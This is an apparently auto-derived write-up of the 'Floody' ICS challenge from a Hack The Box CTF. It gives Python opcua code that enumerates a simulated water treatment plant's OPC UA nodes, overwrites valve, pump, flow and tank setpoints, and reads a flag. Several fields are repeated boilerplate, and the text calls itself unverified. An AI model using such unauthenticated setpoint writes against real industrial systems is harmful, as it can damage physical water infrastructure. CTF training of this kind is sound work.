# Synopsis (!)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-46908181DD3A5F65`
> Repository: hackthebox/business-ctf-2025
> Original path: ics/floody/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/ics/floody/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Floody 19th April 2025 Prepared By: r3dsh3rl0ck Challenge Author(s): r3dsh3rl0ck Difficulty: Easy

## Concept

Floody 19th April 2025 Prepared By: r3dsh3rl0ck Challenge Author(s): r3dsh3rl0ck Difficulty: Easy

## Objective

Reproduce the documented solution for Synopsis (!) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic knowledge of OPC UA client operations
- Familiarity with Python and the opcua library
- Understanding of ICS concepts (e.g., valves, pumps, sensors)
- Logical deduction for sequencing operations

## Tools

python

## Phases

### enumeration: Enumerating Nodes

Using the python-opcua library, we connect to the server and enumerate nodes under 2:WaterTreatmentPlant, ash shown below The result is shown below: Pump: Status (On/Off), Speed (RPM, likely pump control). Tank: WaterLevel (meters, matches Tank Level), Volume (liters). Valve: Status (Open/Closed), PercentOpen (0-100%, flow control). Sensors: Pressure (bar), FlowRate (L/s, matches Flow). Maintenance: SecretLog ("Null").

```python
nodes = {}
    for node in plant.get_children():
        node_name = node.get_browse_name().Name
        print(f"{node_name}:")
        for child in node.get_children():
            child_name = child.get_browse_name().Name
            try:
                value = child.get_value()
                print(f"  {child_name}: {value}")
                nodes[f"{node_name}/{child_name}"] = child
            except:
                pass
```

**Expected:** shown below The result is shown below: Pump: Status (On/Off), Speed (RPM, likely pump control).

### exploitation: Executing the Exploit

The exploit connects to the server, lists all nodes and their values under 2:WaterTreatmentPlant, sets the values in the specified order with confirmation messages, and reads the flag from the maintenance log. After setting the correct values the response of the server inform us that the maintenace log is updated. Finally, we read the maintenace object.

```python
from opcua import Client
import time

url = "opc.tcp://127.0.0.1:4840"
client = Client(url)
try:
    client.connect()
    plant = client.get_root_node().get_child(["0:Objects", "2:WaterTreatmentPlant"])
    
    nodes = {}
    for node in plant.get_children():
        node_name = node.get_browse_name().Name
        print(f"{node_name}:")
        for child in node.get_children():
            child_name = child.get_browse_name().Name
            try:
                value = child.get_value()
                print(f"  {child_name}: {value}")
                nodes[f"{node_name}/{child_name}"] = child
            except:
                pass
    
    for key, value in [
        ("Valve/PercentOpen", 100.0),
        ("Pump/Speed", 1600.0),
        ("Sensors/FlowRate", 4.0),
        ("Tank/WaterLevel", 5.0)
    ]:
        node = nodes.get(key)
        if node:
            node.set_value(value)
            print(f"[+] Set {key} to {value}")
            time.sleep(3)
    
    flag_node = nodes.get("Maintenance/SecretLog")
    if flag_node:
        print(flag_node.get_value())
        
except Exception:
    pass
finally:
    client.disconnect()
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `ics/floody/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/ics/floody/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
